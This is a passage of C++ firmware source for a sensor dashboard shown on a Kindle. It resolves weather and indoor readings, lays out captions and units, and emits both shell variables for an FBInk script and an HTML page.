            unit = kdPressureUnitLabel(skin.pressureUnit);
            dec  = kdPressureDecimals(skin.pressureUnit);
        } else if (strcmp(sl.metric, "temperature") == 0) {
            // The temperature decimals control predates the places and still
            // wins: it is the setting people actually turn, and having it apply
            // to the headline but not to a second temperature would be a
            // puzzle.
            dec = skin.tempDecimals;
        }

        snprintf(out[i].text, sizeof(out[i].text), "%.*f", dec, (double)v);
        kdTrimNegZero(out[i].text);
        // The display unit, which is not always the sensor's: a temperature
        // wants the degree sign the page has always shown, not the pipeline's
        // machine-readable "C". Pressure is the exception — it was re-united
        // above and carries its own label.
        if (strcmp(sl.metric, "pressure") != 0) unit = kdSlotUnit(sl, unit);
        if ((sl.flags & KSLOTF_UNIT) && unit) {
            strncpy(out[i].unit, unit, sizeof(out[i].unit) - 1);
            out[i].unit[sizeof(out[i].unit) - 1] = '\0';
        }
        out[i].label = kdSlotLabel(sl);
        out[i].ok    = true;
        out[i].ts    = rd.ts;

        // Only a reading that is still coming: a rule goes on firing after its
        // sensor has stopped.
        if (out[i].state == KDA_FRESH)
            kdAlertFor(sl.sensorId, sl.metric, now, skin.pressureUnit,
                       out[i].alert, sizeof(out[i].alert));

        // The three-hour tendency, for the place that asked for one. Pressure
        // is the only metric it is defined for — a rising AQI is a number going
        // up, a rising barometer is a forecast — so the flag is quietly ignored
        // elsewhere rather than drawing an arrow that means nothing.
        if (out[i].state == KDA_FRESH &&
            (sl.flags & KSLOTF_TREND) && (skin.showFlags & KSHOW_TENDENCY) &&
            strcmp(sl.metric, "pressure") == 0) {
            TrendRing::Hour h[TrendRing::HOURS];
            if (trendRing.series(sl.sensorId, "pressure", now, h)) {
                const Tendency t = pressureTendency(h);
                if (t.have) out[i].arrow = KD_TEND_ARROWS[t.idx];
            }
        }
    }
}

/// Which places have something to draw — the input to the closing-up rules.
static void kdZoneVisibility(const KdResolved* res, bool visible[KZ_COUNT]) {
    for (int i = 0; i < KZ_COUNT; i++) visible[i] = res[i].ok;
}

/// The line under the headline: the hero metric's 24-hour low-to-high, and how
/// old its reading is.
///
/// Built here rather than in each renderer because it is one sentence in the
/// page's language, and two renderers composing it separately is two places for
/// the wording, the unit and the rounding to drift apart.
static void kdSubLine(char* buf, size_t n, const KindleConfig& skin,
                      const KdResolved& hero, uint32_t now) {
    buf[0] = '\0';
    const KindleZones& zones = kdSlots();
    const KindleSlot&  sl    = zones.z[KZ_HERO];
    size_t at = 0;

    // Nothing to range over: the line says since when there has been no reading.
    if (hero.ok && hero.state == KDA_GONE) {
        if (hero.age) {
            char ago[20];
            kdAgeShort(ago, sizeof(ago), hero.age);
            snprintf(buf, n, KD_T("no data for %s", "няма данни от %s"), ago);
        } else {
            snprintf(buf, n, "%s", KD_T("no reading", "няма данни"));
        }
        return;
    }

    if ((skin.showFlags & KSHOW_RANGE) && sl.used()) {
        TrendRing::Hour h[TrendRing::HOURS];
        float mn, mx;
        if (trendRing.series(sl.sensorId, sl.metric, now, h) &&
            windowExtremes(h, mn, mx)) {
            const int dec = (strcmp(sl.metric, "temperature") == 0)
                          ? skin.tempDecimals : kdSlotDecimals(sl);
            char lo[16], hi[16];
            snprintf(lo, sizeof(lo), "%.*f", dec, (double)mn);
            snprintf(hi, sizeof(hi), "%.*f", dec, (double)mx);
            kdTrimNegZero(lo);
            kdTrimNegZero(hi);
            at += snprintf(buf + at, n - at, "%s %s %s%s",
                           lo, KD_T("to", "до"), hi, hero.unit);
            if (at >= n) { buf[n - 1] = '\0'; return; }
        }
    }

    // The age, and only when it is worth saying. A reading a minute old is
    // current; one an hour old is the thing the reader needs to know about.
    if (((sl.flags & KSLOTF_AGE) || hero.state == KDA_OLD) && hero.ok && hero.age) {
        const uint32_t mins = hero.age / 60u;
        if (mins >= 2) {
            const char* sep = at ? "  ·  " : "";
            if (mins < 60)
                snprintf(buf + at, n - at, "%s%u%s", sep, (unsigned)mins,
                         KD_T(" min old", " мин"));
            else
                snprintf(buf + at, n - at, "%s%u%s", sep, (unsigned)(mins / 60),
                         KD_T(" h old", " ч"));
        }
    }
    buf[n - 1] = '\0';
}

/// What a place's caption carries after it: the limit of an alert that is
/// firing, " > 25"; or the reading's age, " · 35 мин", always once it is old and
/// from two minutes when the place asked for it; or nothing.
static void kdCapAge(char* out, size_t n, const KdResolved& r, const KindleSlot& sl) {
    out[0] = '\0';
    if (r.alert[0]) { snprintf(out, n, " %s", r.alert); return; }
    if (!r.ok || !r.age) return;
    if (r.state == KDA_FRESH && (!(sl.flags & KSLOTF_AGE) || r.age < 120u)) return;
    char a[20];
    kdAgeShort(a, sizeof(a), r.age);
    snprintf(out, n, " \xC2\xB7 %s", a);
}

/// Whether a place is drawn white on black: it was set so, or an alert on it is
/// firing. The headline's plate is under the value beside it as well.
static bool kdPlated(const KdResolved* res, int zone) {
    return (kdSlots().z[zone].flags & KSLOTF_INV) || res[zone].alert[0] ||
           (zone == KZ_HERO && res[KZ_BIG].alert[0] && (config.kindle.showFlags & KSHOW_BIG));
}

/// The outdoor heading, with the alert on the headline or on the value beside
/// it, neither of which has a caption: "НАВЪН > 30", "НАВЪН · ВЛАЖНОСТ > 80".
static void kdGroupOutText(char* out, size_t n, const KdResolved* res) {
    const bool big = !res[KZ_HERO].alert[0] && res[KZ_BIG].alert[0] &&
                     (config.kindle.showFlags & KSHOW_BIG);
    const KdResolved& r = res[big ? KZ_BIG : KZ_HERO];
    snprintf(out, n, "%s%s%s%s%s", kdGroupOutLabel(kdSlots()),
             big ? " \xC2\xB7 " : "", big ? r.label : "", r.alert[0] ? " " : "", r.alert);
}

/// The indoor heading, with the first reading's age or alert after it: that one
/// has no caption of its own to carry it.
static void kdGroupInText(char* out, size_t n, const KdResolved* res,
                          const uint8_t* used, int cnt) {
    char age[28];
    age[0] = '\0';
    if (cnt > 0) kdCapAge(age, sizeof(age), res[used[0]], kdSlots().z[used[0]]);
    snprintf(out, n, "%s%s", kdGroupInLabel(kdSlots()), age);
}

/// A caption as it is drawn: upper case, its age or its unit after it, and as
/// large as its cell lets it be. ONE FOR BOTH RENDERERS, and worked out here:
/// neither the browser page nor the panel can measure what it drew.
struct KdCap {
    char    text[64];      ///< the label and its age, upper case
    char    unit[12];      ///< the wall grid's unit, for after " / "
    uint8_t sz;            ///< design px
};

// ---------------------------------------------------------------------------
// The shell renderer's half
// ---------------------------------------------------------------------------
/// Emit the eleven places for update_dash.sh.
///
/// The keys are named after the places rather than numbered, so the script says
/// `$Z_HERO_VALUE` and a person reading it knows where that lands. GRID_ZONES
/// and IN_ZONES carry the closing-up: they list only the places that survived,
/// in order, so the script iterates a list instead of re-deriving the rule.
// ---------------------------------------------------------------------------
// The layout, for what is on the page
// ---------------------------------------------------------------------------
/// The widest one place can print, for the layout to size it by — its reading
/// widened to the most digits its metric reaches, with its unit, and with the
/// tendency arrow if it is a place that draws one. The arrow counts whether or
/// not there is a tendency yet: it appears three hours after a restart, and a
/// layout that made room for it only then would shrink the grid at that hour.
///
/// `firstIn`: the indoor row's first place, which an indoor temperature sizes
/// without the reserved minus — see kdFlowFirstInAdvance().
///
/// `capArrow`: the wall page's grid, whose arrow goes on the caption's line
/// with the unit (kdWallUnits()), and so takes nothing from the figures.
static uint16_t kdPlaceAdvance(const KindleConfig& skin, const KindleSlot& sl,
                               const KdResolved& r, bool firstIn = false,
                               bool capArrow = false) {
    const bool arrow = !capArrow && (sl.flags & KSLOTF_TREND) &&
                       (skin.showFlags & KSHOW_TENDENCY) && strcmp(sl.metric, "pressure") == 0;
    // `text` is a zero at the place's own decimals when there is no reading, so
    // a sensor going quiet does not resize the row it stands in.
    return firstIn ? kdFlowFirstInAdvance(sl.metric, r.text, r.unit, arrow)
                   : kdFlowWorstAdvance(sl.metric, r.text, r.unit, arrow);
}

/// The value beside the headline as it prints, with its unit and the arrow
/// kdPlaceAdvance() counts; `sized` for the two figures it is laid out for.
static uint16_t kdHeadAdvance(const KindleConfig& skin, const KindleSlot& sl,
                              const KdResolved& r, bool sized = false) {
    const bool arrow = (sl.flags & KSLOTF_TREND) && (skin.showFlags & KSHOW_TENDENCY) &&
                       strcmp(sl.metric, "pressure") == 0;
    return (uint16_t)(sized ? kdFlowPairAdvance(sl.metric, r.text, r.unit, arrow)
                            : kdFlowFieldAdvance(r.text, r.unit, arrow));
}

/// Where everything goes on this render. ONE CALL, USED BY BOTH RENDERERS, for
/// the reason the places are resolved once: the browser page and the panel
/// must not disagree about which cell is on which row or how big it is.
///
/// `res` is the places as kdResolveZones() left them; `standalone` is whether
/// the forecast band is on the page; `haveSub` whether the line under the
/// headline has anything in it; `html` whether it is for the browser page.
static KdFlow kdFlowFor(const KindleConfig& skin, const KdResolved res[KZ_COUNT],
                        bool standalone, bool haveSub, bool html, bool land,
                        bool inCol, bool wall) {
    const KindleZones& zones = kdSlots();
    bool visible[KZ_COUNT];
    kdZoneVisibility(res, visible);

    KdFlowIn in;
    in.chart    = (skin.showFlags & KSHOW_CHART) != 0;
    in.week     = (skin.showFlags & KSHOW_WEEK) != 0;
    in.forecast = !standalone;
    in.sub      = haveSub;
    in.clock    = (kdShowMask(skin) & KSHOW_CLOCK) != 0;
    in.land     = land;
    in.outPct   = (uint8_t)kdOutSizePct(skin);
    in.inPct    = (uint8_t)kdInSizePct(skin);
    in.inColOk  = inCol;
    in.wall     = wall && !land;
    // The headline and the value beside it, so the flow can fit the two on
    // one line — as the page draws them: the second only when it is switched
    // on and has a reading. The headline BY WHAT IT PRINTS; the second by
    // that and by the two figures it is sized for (kdFlowPairAdvance()), so
    // it keeps its size and the headline takes what is left — see
    // kdFlowHeadFit().
    if (zones.z[KZ_HERO].used() && res[KZ_HERO].ok)
        in.heroAdv = kdHeadAdvance(skin, zones.z[KZ_HERO], res[KZ_HERO]);
    if ((skin.showFlags & KSHOW_BIG) && zones.z[KZ_BIG].used() && res[KZ_BIG].ok) {
        in.bigAdv    = kdHeadAdvance(skin, zones.z[KZ_BIG], res[KZ_BIG]);
        in.bigFitAdv = kdHeadAdvance(skin, zones.z[KZ_BIG], res[KZ_BIG], true);
    }

    uint8_t used[KZ_GRID_COUNT];
    const int n = (skin.showFlags & KSHOW_GRID) ? kdGridUsed(zones, visible, used) : 0;
    in.nGrid = (uint8_t)n;
    for (int i = 0; i < n; i++)
        in.gridAdv[i] = kdPlaceAdvance(skin, zones.z[used[i]], res[used[i]], false, in.wall);

    uint8_t inUsed[KZ_INDOOR_COUNT];
    const int m = (skin.showFlags & KSHOW_INSIDE) ? kdIndoorUsed(zones, visible, inUsed) : 0;
    in.nIn = (uint8_t)m;
    // The first by kdFlowFirstInAdvance(): closer to what it prints, like the
    // headline across the rule.
    for (int i = 0; i < m; i++)
        in.inAdv[i] = kdPlaceAdvance(skin, zones.z[inUsed[i]], res[inUsed[i]], i == 0);

    return html ? kdFlowComputeHtml(in) : kdFlowCompute(in);
}

/// The places and the layout, resolved once for a render. Both handlers need
/// the same three things in the same order, and the layout cannot be worked out
/// before the places are.
struct KdRender {
    KdResolved res[KZ_COUNT];
    char       sub[96];
    KdFlow     flow;
    bool       chartFine = false;   ///< the first two hours — kdChartWantsFine()
    KdChartPick chart;              ///< the chart's two lines — kdChartPick()
    /// The wall page's grid units, moved off the value onto its caption —
    /// see kdWallUnits(). Empty for a place whose unit stayed.
    char       capUnit[KZ_GRID_COUNT][sizeof(KdResolved::unit)] = {};
    /// The wall page's outdoor line behind the headline: the chart's switch,
    /// on a page that has no chart (kdWallSkin()).
    bool       heroLine = false;
    KdBanner   ban;                 ///< the firing alerts' strip — kdBanner()
};

/// THE UNIT ON THE CAPTION'S LINE on the wall page's grid, "НАЛЯГ / hPa", so
/// the cell's width goes to the figures: "1010 hPa" and "14 µg/m³" set two to
/// a row in half a 352 px column came out at 47 px. A degree or a per cent
/// sign stays on its number — it is narrow, and "РОСА / °" reads as nothing.
static bool kdUnitToCaption(const char* unit) {
    return unit[0] && strncmp(unit, "\xC2\xB0", 2) != 0 && strcmp(unit, "%") != 0;
}

static void kdWallUnits(KdRender& r) {
    for (int i = 0; i < KZ_GRID_COUNT; i++) {
        KdResolved& z = r.res[KZ_G1 + i];
        r.capUnit[i][0] = '\0';
        if (!kdUnitToCaption(z.unit)) continue;
        memcpy(r.capUnit[i], z.unit, sizeof(z.unit));
        z.unit[0] = '\0';
    }
}

/// How wide a captioned place's cell is: the grid's by the row it is on, the
/// indoor ones' by how the layout set them. 0 for a place with no caption.
static int kdCellW(const KdRender& r, int zone) {
    const KdFlow& f = r.flow;
    bool visible[KZ_COUNT];
    kdZoneVisibility(r.res, visible);
    uint8_t used[KZ_GRID_COUNT];
    if (kdZoneIsGrid((uint8_t)zone)) {
        const int n = kdGridUsed(kdSlots(), visible, used);
        for (int row = 0, at = 0; row < f.gridNRows; at += f.gridRows[row++])
            for (int c = 0; c < f.gridRows[row] && at + c < n; c++)
                if (used[at + c] == zone) return f.colLW / f.gridRows[row] - (f.wall ? 24 : 8);
        return 0;
    }
    const int n = kdIndoorUsed(kdSlots(), visible, used);
    if (n < 2 || used[0] == zone) return 0;
    if (f.inVcol) return f.inW - 6;
    const int side = f.inW - f.inW * f.inW1Pm / 1000;
    return (f.inCol ? side : side / (n - 1)) - 6;
}

static KdCap kdCaption(const KdRender& r, int zone) {
    KdCap c;
    const KindleSlot& sl = kdSlots().z[zone];
    const KdResolved& z  = r.res[zone];
    const char* arrow = r.flow.wall && kdZoneIsGrid((uint8_t)zone) ? z.arrow : "";
    char age[28], tail[32], label[64];
    kdCapAge(age, sizeof(age), z, sl);
    c.unit[0] = '\0';
    // The age takes the unit's room on the wall page: both do not fit, and an
    // old "1010" is still a pressure under its own name.
    if (kdZoneIsGrid((uint8_t)zone) && !age[0])
        memcpy(c.unit, r.capUnit[zone - KZ_G1], sizeof(c.unit));
    if (c.unit[0]) snprintf(tail, sizeof(tail), " / %s", c.unit);
    else           kdUpperUtf8(tail, sizeof(tail), age);
    kdUpperUtf8(label, sizeof(label) - 24, z.label ? z.label : "");
    c.sz = r.flow.labSz;
    const int w = kdCellW(r, zone);
    if (w > 0)
        c.sz = (uint8_t)kdCaptionFit(label, sizeof(label), tail, arrow && *arrow, w,
                                     r.flow.labSz, r.flow.wall ? 14 : 11);
    snprintf(c.text, sizeof(c.text), "%s%s", label, c.unit[0] ? "" : tail);
    return c;
}

#ifdef MODULE_FORECAST_ENABLED
/// The wall page's high and low as large as what they print lets them be:
/// the layout sized them for the widest, "-10°/-20°", and "14°/3°" is half
/// as wide. Up to kdWallFcTempMax(), never below the layout's size.
static void kdWallFcFit(KdFlow& f) {
    const ForecastModule::Data d = forecastModule.snapshot();
    // No isfinite(): a missing high or low is not drawn at all, so whatever
    // size this works out for it goes unused.
    if (!d.valid) return;
    char t[24];
    snprintf(t, sizeof(t), "%d\xC2\xB0/%d\xC2\xB0", (int)lroundf(d.highC), (int)lroundf(d.lowC));
    const unsigned adv = kdFigAdvance(t);
    const int fw = KDF_WALL_X1 - f.fcTempX;
    if (!adv) return;
    const int sz = kdfMin(kdWallFcTempMax(f), (int)(fw * 1000u / adv));
    if (sz > f.fcTempSz) f.fcTempSz = (uint8_t)sz;
}
#endif

/// `inCol`: the renderer knows the two-column indoor row — the browser page
/// always, the FBInk panel when its request says ?col=1. `wall`: the wall page,
/// from kdWallFor().
static void kdRenderBegin(KdRender& r, const KindleConfig& skin, uint32_t now,
                          bool standalone, bool html, bool land, bool inCol = true,
                          bool wall = false) {
    kdBanner(r.ban, skin, now);
    kdResolveZones(skin, r.res, now);
    kdSubLine(r.sub, sizeof(r.sub), skin, r.res[KZ_HERO], now);
    // Before the layout, which then sizes the grid by its figures alone.
    if (wall && !land) kdWallUnits(r);
    r.flow = kdFlowFor(skin, r.res, standalone, r.sub[0] != '\0', html, land, inCol, wall);
    // The line under the headline, inside the headline's width.
    if (const unsigned adv = kdAdvanceMille(r.sub)) {
        const int fit = (int)(r.flow.headW * 100000u / (adv * 105u));
        if (fit < r.flow.subSz) r.flow.subSz = (uint8_t)kdfMax(11, fit);
    }
#ifdef MODULE_FORECAST_ENABLED
    if (wall && !land) kdWallFcFit(r.flow);
#endif
}

/// Whether this render is the wall page (KPAGE_WALL): chosen for this
/// renderer — `style` is KindleConfig::pageStyle for the FBInk panel and
/// ::webStyle for the browser page, which are set apart — upright, and for a
/// renderer that knows how to draw it: the browser page always, the panel
/// when its script says ?wall=1. A script from before it gets the desk page it
/// can draw, rather than keys it would drop.
static bool kdWallFor(uint8_t style, uint8_t rot, bool knows) {
    return style == KPAGE_WALL && !kdRotLandscape(rot) && knows;
}

/// The reader's choices as the wall page reads them, on the render's own copy:
/// no chart and no week strip, whatever their switches say — the page has no
/// room for either, and a line one pixel wide does not read across a room —
/// and, unless the rules have been set, the heaviest black ones.
static void kdWallSkin(KindleConfig& skin) {
    skin.showFlags &= (uint16_t)~(KSHOW_CHART | KSHOW_WEEK);
    if (!skin.rules) skin.rules = kdRulesPack(KRULE_THICK, KRULE_BLACK, KRULE_SOLID);
}

static void emitZones(Print* s, const KindleConfig& skin,
                      KdRender& rd) {
    // IN PLACE, not a copy: seven hundred bytes of places on the web server's
    // stack is enough once. Nothing reads them after this but the layout keys,
    // which were worked out before KSHOW_BIG is applied below and do not
    // depend on the second headline value.
    KdResolved* res = rd.res;

    bool visible[KZ_COUNT];
    kdZoneVisibility(res, visible);

    // KSHOW_BIG APPLIED HERE, where the grid's and the indoor row's flags are
    // already applied. The page tests it before drawing the slash and the
    // second headline value; nothing tested it on this side, so switching the
    // second value off left the browser page with one number and the panel
    // with two. A place that is switched off is a place with no reading, which
    // is a shape both renderers already know what to do with — the reader
    // draws nothing for an empty Z_BIG_VALUE.
    if (!(skin.showFlags & KSHOW_BIG)) {
        res[KZ_BIG].ok      = false;
        res[KZ_BIG].text[0] = '\0';
        res[KZ_BIG].unit[0] = '\0';
        res[KZ_BIG].arrow   = "";
    }

    const KindleZones& zones = kdSlots();

    // THE SECOND HEADLINE VALUE IS SUBORDINATE, and the page says so in one
    // line of CSS the panel cannot see: `.v2{color:#444}`, applying whenever
    // the place has not been given an ink of its own (an .ink-* class is
    // emitted later in the sheet and wins when there is one). The panel read
    // only the ink and so drew it in full black, level with the headline it is
    // meant to sit under — "32.4 / 71" as two equal numbers instead of a
    // reading and its companion.
    const bool bigDefaultInk = (zones.z[KZ_BIG].ink != KINK_DARK &&
                                zones.z[KZ_BIG].ink != KINK_MID &&
                                zones.z[KZ_BIG].ink != KINK_LIGHT);

    // Uppercased, because .lab is `text-transform:uppercase` on the page and
    // the panel has no CSS. See kdShellVarUpper().
    char groupOut[72];
    kdGroupOutText(groupOut, sizeof(groupOut), res);
    kdShellVarUpper(s, "Z_GROUP_OUT", groupOut);
    uint8_t inUsed[KZ_INDOOR_COUNT];
    const int inAll = kdIndoorUsed(zones, visible, inUsed);
    char groupIn[72];
    kdGroupInText(groupIn, sizeof(groupIn), res, inUsed, inAll);
    kdShellVarUpper(s, "Z_GROUP_IN",  groupIn);

    kdShellVar(s, "Z_SUB", rd.sub);
    // Its width, for centring it under a headline with nothing beside it.
    kdShellUint(s, "Z_SUB_ADVW", kdAdvanceMille(rd.sub));

    char key[24];
    for (int i = 0; i < KZ_COUNT; i++) {
        // Upper case, because the shell reads these as variable names and the
        // rest of the protocol is upper case.
        const char* k = kdZoneKey((uint8_t)i);
        char up[8];
        size_t j = 0;
        for (; k[j] && j < sizeof(up) - 1; j++)
            up[j] = (k[j] >= 'a' && k[j] <= 'z') ? (char)(k[j] - 32) : k[j];
        up[j] = '\0';

        // A place with nothing to show is sent its dash as the value: every
        // script draws it where the number would be, and centres it as one.
        const bool gone = res[i].ok && res[i].state == KDA_GONE;
        const char* text = gone ? "\xE2\x80\x94" : res[i].ok ? res[i].text : "";
        const char* unit = gone ? "" : res[i].unit;
        const KdCap cap  = kdCaption(rd, i);
        snprintf(key, sizeof(key), "Z_%s_VALUE", up);
        kdShellVar(s, key, text);
        snprintf(key, sizeof(key), "Z_%s_UNIT", up);
        kdShellVar(s, key, unit);
        snprintf(key, sizeof(key), "Z_%s_LABEL", up);
        kdShellVar(s, key, cap.text);
        // Only when it had to come down to fit its cell.
        if (cap.sz != rd.flow.labSz)
            s->printf("Z_%s_LABSZ=%d\n", up, kdFlowPanel(cap.sz, skin.fbinkResW ? skin.fbinkResW : KINDLE_PAGE_W));
        snprintf(key, sizeof(key), "Z_%s_ARROW", up);
        kdShellVar(s, key, res[i].arrow);

        // Every value bold on the wall page, which is read from across a room.
        s->printf("Z_%s_BOLD=%d\n", up,
                  ((zones.z[i].flags & KSLOTF_BOLD) || rd.flow.wall) ? 1 : 0);
        // Extra bold, white on black, and the place's own 24 h line: only
        // when set, as the script forgets all three before each payload.
        if (zones.z[i].flags & KSLOTF_HEAVY) s->printf("Z_%s_HEAVY=1\n", up);
        if (kdPlated(res, i)) s->printf("Z_%s_INV=1\n", up);
        if (zones.z[i].flags & KSLOTF_LINE)  s->printf("Z_%s_LINE=1\n", up);
        // The colour NAME, not the level: the shell hands it straight to
        // FBInk's -C, and translating a number there would be a second copy of
        // a mapping that already lives in KindleSlots.h.
        snprintf(key, sizeof(key), "Z_%s_INK", up);
        kdShellVar(s, key, gone ? "GRAY7" : (i == KZ_BIG && bigDefaultInk && !rd.flow.wall)
                           ? "GRAY4" : kdInkFbink(zones.z[i].ink));

        // HOW WIDE THE PIECES COME OUT, in thousandths of the type size they
        // are drawn at. The shell renderer needs them because a unit is set as
        // a footnote at four tenths of its number and a tendency arrow after
        // that, and FBInk draws one size per call — so each piece is a separate
        // draw at an x that depends on the width of the one before it, and
        // FBInk will not say what that width was.
        // The value's figures at KDF_FIG_SIZE — see kdFigAdvance(): at the
        // estimate's 0.5 the unit was drawn onto the last figure.
        s->printf("Z_%s_VADVW=%u\n", up, gone ? 1000u : kdFigAdvance(text));
        s->printf("Z_%s_UADVW=%u\n", up, kdAdvanceMille(unit));
        // The caption as the panel prints it, upper case, for a grid row of
        // one, which is centred.
        {
            char lup[80];
            // On the wall page the grid's unit is on this line, after it.
            snprintf(lup, sizeof(lup), "%s%s%s", cap.text, cap.unit[0] ? " / " : "", cap.unit);
            if (cap.unit[0]) {
                snprintf(key, sizeof(key), "Z_%s_CAPUNIT", up);
                kdShellVar(s, key, cap.unit);
            }
            s->printf("Z_%s_LADVW=%u\n", up, kdAdvanceMille(lup));
        }

        // The headline needs one more: the whole of it, unit included, because
        // the slash and the second value go after all of it rather than after
        // the number alone.
        if (i == KZ_HERO) {
            char whole[40];
            snprintf(whole, sizeof(whole), "%s%s", text, unit);
            kdShellUint(s, "Z_HERO_ADVW", gone ? 1000u : kdFigAdvance(whole));
        }
    }

    // The survivors, in order. An empty list is a group that draws nothing.
    uint8_t used[KZ_GRID_COUNT];
    const int n = (skin.showFlags & KSHOW_GRID)
                ? kdGridUsed(zones, visible, used) : 0;
    kdShellZoneList(s, "GRID_ZONES", used, n);

    // How they break into rows. Worked out here rather than in the script for
    // the reason the packing always was: the HTML page and the reader must not
    // disagree about which cell is on which row, and a balancing rule written
    // twice is a rule written differently.
    int rows[KZ_GRID_COUNT];
    const int nRows = kdGridRowSplit(n, rows, KZ_GRID_COUNT);
    s->print("GRID_ROWS=\"");
    for (int r = 0; r < nRows; r++) {
        if (r) s->print(' ');
        s->print(rows[r]);
    }
    s->print("\"\n");

    const int inN = (skin.showFlags & KSHOW_INSIDE) ? inAll : 0;
    kdShellZoneList(s, "IN_ZONES", inUsed, inN);
}

// ---------------------------------------------------------------------------
// The HTML renderer's half
// ---------------------------------------------------------------------------
/// One value with its unit and, if it has one, its tendency arrow.
static void appendValue(String& p, const KdResolved& r, const KindleSlot& sl,
                        const char* cls, bool withArrow = true) {
    p += F("<span class=\"");
    p += cls;
    if (sl.flags & KSLOTF_BOLD) p += F(" val-b");
    if (sl.flags & KSLOTF_HEAVY) p += F(" val-x");
    // How dark, per place. Black is the default and emits no class, so a page
    // where nobody has touched this carries no extra markup at all.
    if (sl.ink >= KINK_DARK && sl.ink <= KINK_LIGHT) {
        p += F(" ink-");
        p += "dml"[sl.ink - KINK_DARK];
    }
    p += F("\">");
    if (!r.ok || r.state == KDA_GONE) {
        p += F("<span class=\"dim\">&mdash;</span></span>");
        return;
    }
    p += r.text;
    if (r.unit && *r.unit) {
        // TWO UNITS SET TIGHT AGAINST THE NUMBER, and the rest with a space
        // before them. "8.4 °" and "71 %" are not how either is written;
        // "1008 hPa" is. The degree also rides high rather than sitting on the
        // baseline, where at a third of the value's size it reads as a
        // lower-case o.
        const bool deg   = strcmp(r.unit, "°") == 0;
        const bool tight = deg || strcmp(r.unit, "%") == 0;
        p += F("<span class=\"unit");
        if (deg) p += F(" unit-d");
        p += F("\">");
        if (!tight) p += ' ';
        appendEscaped(p, r.unit);
        p += F("</span>");
    }
    if (withArrow && r.arrow && *r.arrow) {
        p += F("<span class=\"tend\">");
        p += r.arrow;
        p += F("</span>");
    }
    p += F("</span>");
}

/// A caption's box, left open for what goes after its text: its own size when
/// it had to come down to fit, on the same line height so the value under it
/// stays where its neighbour's is.
static void kdLabOpen(String& p, const KdCap& c, const KdFlow& f) {
    p += F("<div class=\"lab\"");
    if (c.sz != f.labSz) {
        p += F(" style=\"font-size:");
        p += kdPx(c.sz);
        p += F("px;letter-spacing:0;line-height:");
        p += kdPx(f.wall ? f.labSz : f.labSz * 6 / 5);
        p += F("px\"");
    }
    p += '>';
    appendEscaped(p, c.text);
}

/// A captioned cell: the label above, the value under it. The grid and the
/// indoor row are the same shape at two sizes, so they are one function.
///
/// `wall`: the wall page's grid, whose unit (`capUnit`) and tendency arrow go
/// on the caption's line — see kdWallUnits().
static void appendCell(String& p, const KdRender& rd, int zone,
                       const char* valueClass, bool caption = true, bool wall = false,
                       const char* lineZone = nullptr, int lineW = 0, int lineH = 0) {
    const KdResolved& r  = rd.res[zone];
    const KindleSlot& sl = kdSlots().z[zone];
    const bool capArrow = wall && r.arrow && *r.arrow;
    const bool inv = kdPlated(rd.res, zone);
    if (inv) p += F("<div class=\"inv\">");
    if (caption) {
        const KdCap c = kdCaption(rd, zone);
        kdLabOpen(p, c, rd.flow);
        if (c.unit[0] || capArrow) {
            p += F(" <span class=\"lu\">");
            if (c.unit[0]) { p += F("/ "); appendEscaped(p, c.unit); p += ' '; }
            if (capArrow) p += r.arrow;
            p += F("</span>");
        }
        p += F("</div>");
    }
    p += F("<div class=\"cv\">");
    // The place's own 24 h line behind its value (KSLOTF_LINE, wall grid).
    if (lineZone && (sl.flags & KSLOTF_LINE)) {
        // At the cell's own shape, as the panel asks for it (update_dash.sh
        // draw_line): an image of another shape is stretched into the cell.
        p += F("<img class=\"cl\" src=\"/kindle/graph.bmp?line=1&amp;w=");
        p += lineW > 0 ? lineW : 200;
        p += F("&amp;h=");
        p += lineH > 0 ? lineH : 64;
        p += F("&amp;z=");
        p += lineZone;
        if (inv) p += F("&amp;inv=1");
        p += F("\" alt=\"\" onerror=\"kdImgRetry(this)\">");
    }
    appendValue(p, r, sl, valueClass, !capArrow);
    p += F("</div>");
    if (inv) p += F("</div>");
}

/// One of the grid's rows: the cells from `at` of the `n` places in `used`,
/// as many as the layout put on row `r`. Returns where the next row starts.
static int appendGridRow(String& p, const KdRender& rd, const uint8_t* used, int n,
                         int at, int r) {
    const KindleZones& zones = kdSlots();
    const int cols = rd.flow.gridRows[r];
    p += F("<table class=\"grid\"><tr>");
    for (int c = 0; c < cols && at < n; c++, at++) {
        // A row of one is centred in the column, as the headline is.
        p += (cols == 1) ? F("<td class=\"c1\" width=\"") : F("<td width=\"");
        p += (int)(100 / cols);
        p += F("%\">");
        appendCell(p, rd, used[at], "gv", true, rd.flow.wall,
                   rd.flow.wall ? kdZoneKey(used[at]) : nullptr,
                   rd.flow.colLW / cols - 14, rd.flow.gridValSz);
        p += F("</td>");
    }
    p += F("</tr></table>");
    return at;
}

/// The whole top of the page: the outdoor headline and grid on the left, the
/// clock and the indoor row on the right.
/// The outdoor group: its heading, the headline, the line under it, the grid.
/// The outdoor heading, or the firing alerts' strip in its place.
static void appendOutHead(String& p, const KdRender& rd) {
    if (rd.ban.text[0]) {
        appendEscaped(p, rd.ban.text);
        if (rd.ban.sub[0]) { p += F(" &middot; "); appendEscaped(p, rd.ban.sub); }
        return;
    }
    char head[72];
    kdGroupOutText(head, sizeof(head), rd.res);
    appendEscaped(p, head);
}

static void appendOutdoor(String& p, const KindleConfig& skin, const KdRender& rd,
                          const bool visible[KZ_COUNT]) {
    const KdResolved* res = rd.res;
    const KdFlow& flow = rd.flow;
    const KindleZones& zones = kdSlots();

    // ── The outdoor headline ────────────────────────────────────────────────
    const bool inv = kdPlated(res, KZ_HERO);
    if (inv) p += F("<div class=\"inv\">");
    p += rd.ban.text[0] ? F("<div class=\"lab ban\">") : F("<div class=\"lab\">");
    appendOutHead(p, rd);
    // The battery badge warns about the node feeding this page, so it belongs
    // on this heading — where it has always been.
    if ((skin.showFlags & KSHOW_BATTERY) && batteryWarningActive())
        appendBatteryBadge(p);
    // NOTHING BESIDE THE HEADLINE, AND IT IS CENTRED: a lone number hard
    // against the left edge left the rest of its column white. The line under
    // it goes with it, so the two still read as one block.
    const bool big = (skin.showFlags & KSHOW_BIG) && zones.z[KZ_BIG].used() &&
                     res[KZ_BIG].ok;
    p += big ? F("</div><div class=\"head\">") : F("</div><div class=\"head ctr\">");

    appendValue(p, res[KZ_HERO], zones.z[KZ_HERO], "v1");
    if (big) {
        p += F("<span class=\"slash\">/</span>");
        appendValue(p, res[KZ_BIG], zones.z[KZ_BIG], "v2");
    }
    p += F("</div>");

    if (rd.sub[0]) {
        p += big ? F("<div class=\"sub\">") : F("<div class=\"sub ctr\">");
        appendEscaped(p, rd.sub);
        p += F("</div>");
    }
